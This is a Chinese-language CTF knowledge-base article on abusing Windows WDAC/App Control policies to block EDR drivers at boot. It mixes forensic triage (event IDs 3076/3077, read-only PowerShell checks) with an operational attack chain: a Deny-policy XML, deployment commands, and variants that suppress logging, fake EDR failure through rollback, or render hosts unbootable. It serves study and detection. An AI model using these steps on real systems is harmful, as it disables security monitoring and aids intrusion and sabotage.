---
title: CTF Misc - WDAC 策略滥用屏蔽 EDR
categories: ["misc"]
topics:
  - wdac
  - app-control
  - edr-evasion
  - boot-driver
signals:
  - 系统只剩 Defender 工作，第三方 EDR 服务全部停止且启动类型被改为禁用
  - CodeIntegrity/Operational 出现 3077 阻止与 3076 审计事件
  - C:\Windows\System32\CodeIntegrity 下出现新的 SiPolicy.p7b 或 CiPolicies\Active\*.cip
  - Win32_DeviceGuard 的 CodeIntegrityPolicyEnforcementStatus 从关闭变为强制
  - EDR 的 ELAM 驱动未加载，驱动文件仍在磁盘但服务依赖启动失败
  - 重启前一切正常、重启后 EDR 消失，期间没有任何卸载日志
  - 事件日志里出现「Code Integrity determined that the image failed validation」
  - 安全产品控制台显示设备离线，但系统仍可正常执行未签名程序（策略未覆盖用户态）
load_when: "加载本文的条件：需要在 Windows 上研究应用控制策略滥用、解释 EDR 重启后消失、从策略文件与事件号反推屏蔽顺序、或 CTF 中给出只剩 Defender 的主机要求定位原因时。"
---

# CTF Misc - WDAC 策略滥用屏蔽 EDR

> **适用版本**：Windows 10 1903+ 支持多策略（`.cip`）；单策略 `SiPolicy.p7b` 全版本可用；Windows 11 22H2+ 默认启用 HVCI 的机型策略约束更强；Server 2016+ 同。
> **最后更新**：2026-12-14
> **覆盖**：WDAC/App Control 策略形态、Deny 规则与 Supplemental 语义、ELAM 阶段断链、3076/3077 取证、部署与回滚、CTF 出题面。
> **参考**：Microsoft Learn App Control for Business、ConfigCI 模块、ELAM 文档、HVCI 文档、2024–2025 的 WDAC 武器化公开研究。
> **边界**：与 `knowledge/misc-windows-driver-signing.md` 的 DSE/驱动签名族、`knowledge/misc-windows-byovd.md` 的合法驱动滥用分工，本文只讲「用应用控制策略让 EDR 起不来」。

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

1. **只剩 Defender**：`Get-Service | Where-Object { $_.DisplayName -match 'CrowdStrike|Sentinel|Carbon|Cortex|Trellix' }` 全部 `Stopped`，`StartType` 被改成 `Disabled` 或服务根本不存在。
2. **策略文件新增**：`Get-ChildItem C:\Windows\System32\CodeIntegrity -Force` 里 `SiPolicy.p7b` 的 `LastWriteTime` 晚于系统安装时间；多策略机型看 `CiPolicies\Active\*.cip` 的 GUID 文件名。
3. **3077 阻止**：`Get-WinEvent -LogName 'Microsoft-Windows-CodeIntegrity/Operational' | Where-Object Id -in 3076,3077` 能看到 EDR 驱动路径与「failed validation」描述；3076 是审计（本应阻止但未阻止），3077 是实际阻止。
4. **策略状态变化**：`Get-CimInstance -ClassName Win32_DeviceGuard -Namespace root\Microsoft\Windows\DeviceGuard` 的 `CodeIntegrityPolicyEnforcementStatus` 从 0（关闭）变成 1/2（审计/强制），同时 `SecurityServicesRunning` 里 HVCI 可能为 1。
5. **驱动还在、服务不起**：`C:\Windows\System32\drivers\*edr*.sys` 文件存在且签名有效，但 `sc qc <service>` 显示依赖的内核驱动未加载，`System` 日志有 7000/7026。
6. **重启分界**：EDR 最后一次心跳与系统启动时间之间没有卸载/停止日志；`Get-WinEvent -LogName System | Where-Object Id -eq 6005` 找到启动点，前后对比服务列表。
7. **策略未覆盖用户态**：未签名的 `calc.exe` 副本仍能运行、PowerShell 脚本不受限，说明策略只拦了启动驱动（Deny 规则按文件/签名匹配），不是全量 App Control。
8. **事件号断档**：CodeIntegrity 日志在 3077 之后没有对应的 3076 审计，说明策略是直接强制而非先审计；`Microsoft-Windows-CodeIntegrity/Verbose` 可能被关闭。
9. **策略来源可疑**：`C:\Windows\System32\CodeIntegrity\CiPolicies\Active` 下的 `.cip` 没有对应的部署日志（`Microsoft-Windows-AppLocker`/Intune 管理通道），说明是本地投放。
10. **回滚痕迹**：`CiTool --list-policies` 或注册表 `HKLM\SYSTEM\CurrentControlSet\Control\CI\Policy` 的 `PolicyGuid` 与文件 GUID 不一致时，说明策略被替换过。

## 核心知识点

### 策略形态：单策略 p7b 与多策略 CIP

WDAC（现称 App Control for Business）在 Windows 10 1903 之前只支持**单策略**：一个 `SiPolicy.p7b`，编译后放在 `C:\Windows\System32\CodeIntegrity\`，重启生效；1903 之后支持**多策略**，活动策略以 `{GUID}.cip` 形式放在 `CodeIntegrity\CiPolicies\Active\`，可以叠加多个策略，且支持 `Supplemental` 策略在不替换基础策略的情况下追加规则。

- 单策略文件：`SiPolicy.p7b`（二进制 CIP），由 `New-CIPolicy` + `ConvertFrom-CIPolicy` 生成。
- 多策略文件：`.cip`，由 `CiTool --update-policy <file> -json` 部署，`CiTool --list-policies` 查看。
- 策略 ID 与版本：XML 里 `<PolicyID>` 是 GUID，`<VersionEx>` 是版本号；同一 GUID 的不同版本会替换旧策略。

对攻击方而言，单策略的优点是「一个文件 + 重启」即可，缺点是文件位置固定、易被 EDR 监控；多策略的优点是可以在不碰基础策略的情况下追加 Supplemental，缺点是部署需要管理员权限与正确的 GUID。

### 策略内容：Deny 规则、Signers 与 Supplemental 语义

一份最小策略的骨架：

```xml
<SiPolicy xmlns="urn:schemas-microsoft-com:sipolicy">
  <VersionEx>10.0.0.1</VersionEx>
  <PolicyTypeID>{...}</PolicyTypeID>
  <PlatformID>{...}</PlatformID>
  <Rules>
    <Rule><Option>Enabled:Unsigned System Integrity Policy</Option></Rule>
    <Rule><Option>Enabled:Advanced Boot Options Menu</Option></Rule>
    <Rule><Option>Enabled:Update Policy No Reboot</Option></Rule>
  </Rules>
  <FileRules>
    <Deny ID="ID_DENY_EDR" FileName="edr_driver.sys" MinimumFileVersion="0.0.0.0" />
  </FileRules>
  <SigningScenarios>
    <SigningScenario Value="131" ID="ID_SIGNINGSCENARIO_DRIVERS">
      <ProductSigners>
        <FileRulesRef><FileRuleRef RuleID="ID_DENY_EDR" /></FileRulesRef>
      </ProductSigners>
    </SigningScenario>
  </SigningScenarios>
</SiPolicy>
```

- `Deny` 规则可以按 `FileName`、`FilePath`、`Hash`、`FileVersion` 匹配；只写文件名时对任意目录的同名文件生效，容易误伤但投放简单。
- `Supplemental` 策略只允许追加 `Deny`/`Allow` 规则，不能改核心选项；这是「不替换基础策略」的关键。
- `UpdatePolicySigners` 决定谁能更新策略；如果原策略没有允许你的签名者，`CiTool` 会拒绝部署。
- `Enabled:Unsigned System Integrity Policy` 允许未签名的策略被加载，是本地实验与攻击的常见选项；生产环境通常要求签名策略。

### 启动链为何在 ELAM 阶段断

Windows 启动时，`ci.dll` 先做内核完整性检查，再加载 **ELAM（Early Launch Anti-Malware）** 驱动；ELAM 驱动的加载发生在普通 boot-start 驱动之前。App Control 策略对驱动映像的校验在 `CiInitialize` 之后、驱动加载之前完成，因此：

1. 策略里的 `Deny` 命中 EDR 的 ELAM 驱动 → 该驱动被拒，`3077` 记录。
2. EDR 的普通内核驱动依赖 ELAM 驱动初始化，随之启动失败。
3. EDR 的用户态服务依赖内核驱动，服务进入 `Stopped`；若服务被设为 `Boot`/`System` 启动，`sc` 会记录依赖失败。
4. 系统继续启动，Defender 作为内置 AV 不受该策略影响（除非策略也 Deny 了 Defender 的驱动），于是「只剩 Defender」。

关键点：**策略只影响启动阶段之后的新加载**。已经运行的 EDR 进程/驱动不会因为投放策略而立刻消失，必须重启；这也是取证时「重启前正常、重启后消失」的原因。

### 时效性：当前版本窗口与失效分层

| 分层 | 状态 | 说明 |
| --- | --- | --- |
| L1 单策略 p7b | 仍然成立 | Windows 10/11 全版本仍接受 `SiPolicy.p7b`；Win11 22H2+ 默认 HVCI 机型要求策略与 HVCI 兼容 |
| L2 多策略 Supplemental | 条件可用 | 需要基础策略允许 `UpdatePolicySigners`；企业机型常见「不允许本地更新」，此时 `CiTool` 报错 |
| L3 部署通道 | 窗口收窄 | 2024–2026 的 EDR 普遍监控 `CodeIntegrity` 目录写入与 `CiTool` 进程；仅靠「管理员 + 写文件」成功率下降，需要借合法管理通道（Intune/SCCM）或白名单进程 |
| L4 效果 | 仍然成立 | 对 boot-start 驱动的阻断仍然有效；但「策略能拦住所有 EDR 用户态组件」是误解，它只保证驱动加载失败 |
| 历史结论 | 已失效 | 「改注册表 `CI\Policy` 就能禁用 WDAC」在 1903 后不成立；「投放策略后立即生效」也不成立，必须重启 |

判断窗口：先确认 `CiTool --list-policies` 是否允许本地更新（看 `UpdatePolicySigners`），再看目标是否启用 HVCI/安全启动（策略必须兼容），最后看 EDR 是否监控 `CodeIntegrity` 目录。

### 检测与取证：3076/3077、服务状态、策略状态

- **事件**：`Microsoft-Windows-CodeIntegrity/Operational` 的 3077（阻止）与 3076（审计）是核心；3077 的 `Message` 含被拒文件路径与签名者，是唯一直接证据。
- **策略文件**：`SiPolicy.p7b` / `CiPolicies\Active\*.cip` 的 mtime、大小、GUID；与 `HKLM\SYSTEM\CurrentControlSet\Control\CI\Policy` 的 `PolicyGuid` 对账。
- **策略状态**：`Win32_DeviceGuard` 的 `CodeIntegrityPolicyEnforcementStatus`（0 关闭 / 1 审计 / 2 强制）与 `SecurityServicesRunning`。
- **服务状态**：`sc qc <edr service>` 的 `START_TYPE`、依赖驱动；`System` 日志 7000/7026、`Service Control Manager` 的启动失败。
- **驱动枚举**：`driverquery /v` 或 `Get-CimInstance Win32_SystemDriver` 里 EDR 驱动 `State=Stopped`、`StartMode=Boot`。
- **启动时间线**：`Get-WinEvent -LogName System -MaxEvents 50 | Where-Object Id -in 6005,6006,6008` 找到重启点，把 3077 时间与 EDR 最后心跳对齐。

### 部署与回滚的可验证路径

- 部署：`New-CIPolicy` 生成 XML → `ConvertFrom-CIPolicy` 生成 `.p7b` → 复制到 `CodeIntegrity`（单策略）或 `CiTool --update-policy`（多策略）→ 重启。
- 验证：`CiTool --list-policies -json` 的输出里看 `IsEnforced`、`PolicyID`、`Version`；`Get-WinEvent` 看 3076/3077。
- 回滚：删除 `SiPolicy.p7b`/对应 `.cip` 并重启；若策略把 `UpdatePolicySigners` 收紧，需要从 WinRE 或另一管理员上下文删除文件。
- 风险：策略写错会拦掉系统自身驱动（如存储/网络），导致无法启动；实验机上先用审计模式（`Enabled:Audit Mode`）验证。

### CTF 出题面

- 给一台「只有 Defender」的镜像，问 EDR 为什么消失：需要从 3077 事件、策略文件 mtime、服务启动类型三线互证。
- 给一份策略 XML 与事件日志，问「哪些驱动被拦、顺序如何」：考 ELAM 先于普通驱动的加载顺序。
- 给「重启前正常、重启后 EDR 不在」的时间线，问「是卸载还是策略」：卸载有服务停止/文件删除日志，策略只有 3077 与 mtime。
- 给一个「策略投放后连系统都起不来」的现象，问「哪条规则误伤」：考 Deny 规则的匹配面与审计模式。

## 攻击链与解题流程

### Step 1 侦察：确认应用控制现状

**目的**：判断目标是否已有 WDAC 策略、是否允许多策略、是否启用 HVCI，避免投放被拒或把系统拦死。

**命令**：

```powershell
# 只读：策略文件与策略状态
Get-ChildItem 'C:\Windows\System32\CodeIntegrity' -Force | Select-Object Name, Length, LastWriteTime
Get-ChildItem 'C:\Windows\System32\CodeIntegrity\CiPolicies\Active' -ErrorAction SilentlyContinue |
  Select-Object Name, LastWriteTime
Get-CimInstance -ClassName Win32_DeviceGuard -Namespace root\Microsoft\Windows\DeviceGuard |
  Select-Object CodeIntegrityPolicyEnforcementStatus, SecurityServicesRunning, VirtualizationBasedSecurityStatus
```

```powershell
# 只读：已有策略的签名者（决定能否本地更新）
CiTool --list-policies -json
```

**失败分支**：

- `CiTool` 不存在：Win10 1903 之前只有单策略，直接走 `SiPolicy.p7b` + 重启。
- `CiTool --list-policies` 报 `UpdatePolicySigners` 不匹配：说明基础策略不允许本地更新，需要换签名的 Supplemental 或改走管理通道。
- `VirtualizationBasedSecurityStatus=2` 且策略未声明 HVCI 兼容：投放后可能直接被拒，先做审计模式验证。

### Step 2 构造策略：只拦 EDR 驱动

**目的**：写一份最小 Deny 策略，命中 EDR 的 ELAM/内核驱动，尽量不误伤系统驱动。

**命令**：

```powershell
# 生成策略 XML（审计模式先跑）
New-CIPolicy -FilePath .\edr-block.xml -Level FileName -Fallback FileName `
  -UserPEs -MultiplePolicyFormat
# 手工加入 Deny 规则：把 EDR 驱动文件名写进 <FileRules>
```

```xml
<FileRules>
  <Deny ID="ID_DENY_EDR_ELAM" FileName="edr_elam.sys" />
  <Deny ID="ID_DENY_EDR_KERNEL" FileName="edr_kernel.sys" />
</FileRules>
```

**失败分支**：

- `New-CIPolicy` 报「无法确定级别」：先手工写 XML 骨架，再用 `ConvertFrom-CIPolicy` 编译。
- 文件名不唯一：同名的合法驱动也被拦，改用 `FilePath` 或 `Hash` 精确匹配。
- `ConvertFrom-CIPolicy` 报 schema 错误：XML 命名空间或 `<SigningScenario>` 的 `Value`（131 驱动 / 12 用户态）写错。

### Step 3 部署：单策略文件或多策略 CIP

**目的**：把策略放到系统会在启动时加载的位置，并确保更新被接受。

**命令**：

```powershell
# 单策略（需重启）
Copy-Item .\edr-block.p7b 'C:\Windows\System32\CodeIntegrity\SiPolicy.p7b' -Force
# 多策略（1903+）
CiTool --update-policy .\edr-block.cip -json
```

```powershell
# 只读验证：策略是否被接受
CiTool --list-policies -json
Get-ChildItem 'C:\Windows\System32\CodeIntegrity\CiPolicies\Active' | Select-Object Name, LastWriteTime
```

**失败分支**：

- `CiTool` 返回 `0x80070005`：权限不足或策略签名者不在 `UpdatePolicySigners`。
- 复制 `SiPolicy.p7b` 后重启仍无 3077：策略未编译为 CIP、或文件被 EDR 的目录保护还原；检查文件哈希与 mtime。
- 多策略机型上放单策略：Windows 10 1903+ 若已有活动 CIP，`SiPolicy.p7b` 可能被忽略；用 `CiTool` 部署。

### Step 4 重启并验证「只剩 Defender」

**目的**：让策略在 ELAM 阶段生效，确认 EDR 驱动被拒、服务不再启动，同时系统仍可引导。

**命令**：

```powershell
# 只读：重启后核对
Get-WinEvent -LogName 'Microsoft-Windows-CodeIntegrity/Operational' -MaxEvents 100 |
  Where-Object Id -in 3076,3077 | Select-Object TimeCreated, Id, Message
Get-CimInstance Win32_SystemDriver | Where-Object { $_.Name -match 'edr|crowdstrike|sentinel' } |
  Select-Object Name, State, StartMode
Get-Service | Where-Object { $_.DisplayName -match 'CrowdStrike|Sentinel|Carbon' } |
  Select-Object Name, Status, StartType
```

**失败分支**：

- 系统无法引导：策略误伤存储/网络驱动；进 WinRE 删除 `SiPolicy.p7b`/`.cip` 后重启。
- EDR 仍运行：策略只拦了 ELAM 但 EDR 有用户态 watchdog 或第二套驱动；补充 Deny 规则或改用服务层手段。
- 3077 有、服务仍在：EDR 服务可能被设为按需启动并已由其他进程拉起；检查 `StartType` 与依赖。

### Step 5 清理与取证面控制

**目的**：决定是否保留策略、抹掉哪些痕迹，以及验证取证面是否与预期一致（CTF 中用于反推）。

**命令**：

```powershell
# 只读：列出可回滚项
Get-ChildItem 'C:\Windows\System32\CodeIntegrity' -Force -Recurse |
  Select-Object FullName, Length, LastWriteTime
Get-WinEvent -LogName 'Microsoft-Windows-CodeIntegrity/Operational' -MaxEvents 200 |
  Select-Object TimeCreated, Id, ProviderName
```

**失败分支**：

- 删除策略后 EDR 仍不启动：驱动被策略拒绝后服务可能进入禁用状态，需要 `sc config <svc> start= boot` 并重启。
- 事件日志被清空：`wevtutil cl` 会在 `System` 留 104 事件；CodeIntegrity 日志被清空本身是可疑点。
- 策略文件删不掉：目录受 ACL/EDR 保护，需 TrustedInstaller 或 WinRE 上下文。

## 常见变体与绕过

### 变体 1：审计模式先行

先用 `Enabled:Audit Mode` 跑一轮，只产生 3076 不阻止；确认没有误伤系统驱动后再切强制。CTF 中「只有 3076 没有 3077」说明策略处于审计态。

### 变体 2：Supplemental 追加而非替换

不改基础策略，只投一份 Supplemental Deny 规则；优点是基础策略的签名者约束仍在、回滚只需删 Supplemental，缺点是需要基础策略允许 `UpdatePolicySigners`。

### 变体 3：按哈希而非文件名

`Deny` 用 `Hash` 精确命中 EDR 驱动，不误伤同名文件；缺点是驱动一更新就失效，需要重新投放。

### 变体 4：只拦 ELAM 不拦内核驱动

只 Deny ELAM 驱动，让 EDR 的内核驱动初始化失败但文件仍在；取证上表现为「驱动文件存在、服务依赖失败」，比全拦更隐蔽。

### 变体 5：借管理通道投放

通过 Intune/SCCM/GPO 的合法策略通道下发，避开「本地写 CodeIntegrity」的目录监控；代价是需要相应的管理权限与策略签名。

### 变体 6：策略 + 服务禁用组合

策略让驱动起不来，再把 EDR 服务 `StartType` 改为 `Disabled`，避免 watchdog 反复拉起；两层痕迹（3077 + 服务配置变更）都留在系统里。

### 变体 7：策略 + ETW 降级

在策略之外关闭 `Microsoft-Windows-CodeIntegrity/Operational` 或降低日志大小，让 3077 事件不落盘；这是「多层缺口叠加」的典型组合。

### 变体 8：策略回滚后重放

先投放策略让 EDR 失效，取证前删除策略并重启，制造「EDR 自己消失」的假象；破绽是策略文件 mtime 与 3077 事件仍在日志里。

### 变体 9：多策略互相覆盖

部署一份与基础策略同 GUID 的新版本，替换而非追加；`CiTool --list-policies` 里 GUID 不变、Version 变，是替换的证据。

### 变体 10：策略误伤型 DoS

故意 Deny 系统关键驱动，让主机无法引导，作为勒索/破坏的前置；CTF 中常与「恢复被删策略」的取证题结合。

## 工具与脚本模板

1. **CiTool.exe**：`--list-policies`、`--update-policy`，多策略机型的官方入口。
2. **ConfigCI PowerShell 模块**：`New-CIPolicy`、`Merge-CIPolicy`、`ConvertFrom-CIPolicy`。
3. **sigcheck**：核对 EDR 驱动的签名者与版本，确认 Deny 规则命中对象。
4. **Process Monitor**：抓 `CodeIntegrity` 目录写入与 `CiTool` 进程的文件/注册表操作。
5. **Autoruns**：看 EDR 驱动的启动项与服务依赖。
6. **WinDbg**：在 `ci.dll`/`CI!CiValidateImageHeader` 下断，观察策略校验路径。
7. **Event Viewer**：`Microsoft-Windows-CodeIntegrity/Operational` 的 3076/3077。
8. **wevtutil**：导出/查询 CodeIntegrity 日志，核对是否被清空。
9. **DISM/PE 环境**：WinRE 下删除策略文件，验证回滚路径。
10. **Sysinternals `sc`/`driverquery`**：核对驱动状态与启动类型。
11. **NtObjectManager**：查看 `\Device\` 下驱动对象与节对象。
12. **只读核查脚本**（PowerShell，仅枚举）：

```powershell
# 只读：汇总策略、DeviceGuard 状态与 CodeIntegrity 事件
$ci = 'C:\Windows\System32\CodeIntegrity'
Get-ChildItem $ci -Force -ErrorAction SilentlyContinue |
  Select-Object Name, Length, LastWriteTime
Get-ChildItem "$ci\CiPolicies\Active" -Force -ErrorAction SilentlyContinue |
  Select-Object Name, LastWriteTime
Get-CimInstance -ClassName Win32_DeviceGuard -Namespace root\Microsoft\Windows\DeviceGuard |
  Select-Object CodeIntegrityPolicyEnforcementStatus, SecurityServicesRunning
Get-WinEvent -LogName 'Microsoft-Windows-CodeIntegrity/Operational' -MaxEvents 50 -ErrorAction SilentlyContinue |
  Where-Object { $_.Id -in 3076, 3077 } |
  Select-Object TimeCreated, Id, @{n='Msg';e={$_.Message.Substring(0, [Math]::Min(160, $_.Message.Length))}}
```

> 脚本只读取文件元数据、WMI 与事件日志，不部署策略、不改服务；用于 CTF 取证阶段先确认「是否发生过策略投放」。

## 易错点与验证

| 易错点 | 现象 | 根因 | 验证方式 |
| --- | --- | --- | --- |
| 以为投放即生效 | 策略文件已写、EDR 仍运行 | 只影响启动阶段，必须重启 | 对比 EDR 心跳与 `6005` 启动事件时间 |
| 多策略机型放单策略 | 重启后没有 3077 | 1903+ 活动策略走 CIP，p7b 被忽略 | `CiTool --list-policies -json` 看活动策略 |
| Deny 只写文件名 | 同名合法驱动被拦、系统异常 | 文件名匹配面过宽 | 3077 的路径与签名者；改用 Hash/FilePath |
| 未声明 HVCI 兼容 | 策略被拒或系统蓝屏 | HVCI 机型要求策略与代码完整性兼容 | `VirtualizationBasedSecurityStatus` 与策略选项 |
| 策略签名者不在列表 | `CiTool` 返回 `0x80070005` | `UpdatePolicySigners` 限制 | 解析策略 XML 的 `<UpdatePolicySigners>` |
| 删除策略后 EDR 仍不启动 | 服务仍 `Disabled` | 驱动拒载后服务状态被改 | `sc qc` 看 `START_TYPE`，改回 `boot` 再重启 |
| 把 3076 当阻止 | 事件有但 EDR 仍运行 | 3076 是审计、3077 才是阻止 | 按事件 ID 区分，再看策略是否 `Audit Mode` |
| 策略误伤系统驱动 | 主机无法引导 | Deny 规则匹配到存储/网络驱动 | WinRE 删除策略文件，逐条加回验证 |

## 进阶方向

- **策略 diff**：把投放前后的 `SiPolicy.p7b`/`.cip` 做二进制 diff，定位新增的 `Deny` 规则与版本号变化，形成「谁改了什么」的证据链。
- **ELAM 加载顺序取证**：用 ETW 的 `Microsoft-Windows-Kernel-Boot`/`CodeIntegrity` 事件重建启动阶段驱动加载顺序，解释「为什么只有 ELAM 失败」。
- **HVCI 与策略交互**：研究 HVCI 开启时策略的签名与内存完整性要求，以及「策略兼容 HVCI」这一约束如何限制攻击面。
- **管理通道取证**：区分 Intune/SCCM 下发的策略与本地投放（CSP 日志、`PolicyManager` 事件），避免把合法运维误判为攻击。
- **CTF 出题**：把「3077 时间早于 EDR 最后心跳」与「策略 mtime 晚于安装时间」做成两条互斥线索，要求选手判断投放顺序。

## 参考来源

1. [Microsoft Learn — App Control for Business 概览](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/appcontrol)（访问于 2026-12-14）
2. [Microsoft Learn — New-CIPolicy（ConfigCI 模块）](https://learn.microsoft.com/en-us/powershell/module/configci/new-cipolicy)（访问于 2026-12-14）
3. [Microsoft Learn — App Control 事件 ID 与错误消息](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/operations/event-id-and-error-messages)（访问于 2026-12-14）
4. [Microsoft Learn — 部署 App Control 策略](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/operations/deploy-appcontrol-policy)（访问于 2026-12-14）
5. [Microsoft Learn — Early Launch Anti-Malware（ELAM）](https://learn.microsoft.com/en-us/windows-hardware/drivers/install/early-launch-antimalware)（访问于 2026-12-14）
6. [Microsoft Learn — 启用 HVCI](https://learn.microsoft.com/en-us/windows/security/hardware-security/enable-virtualization-based-protection-of-code-integrity)（访问于 2026-12-14）
7. [Microsoft Learn — 审计 App Control 策略事件](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/operations/audit-appcontrol-policy-events)（访问于 2026-12-14）
8. [MITRE ATT&CK — T1562.001 Impair Defenses: Disable or Modify Tools](https://attack.mitre.org/techniques/T1562/001/)（访问于 2026-12-14）
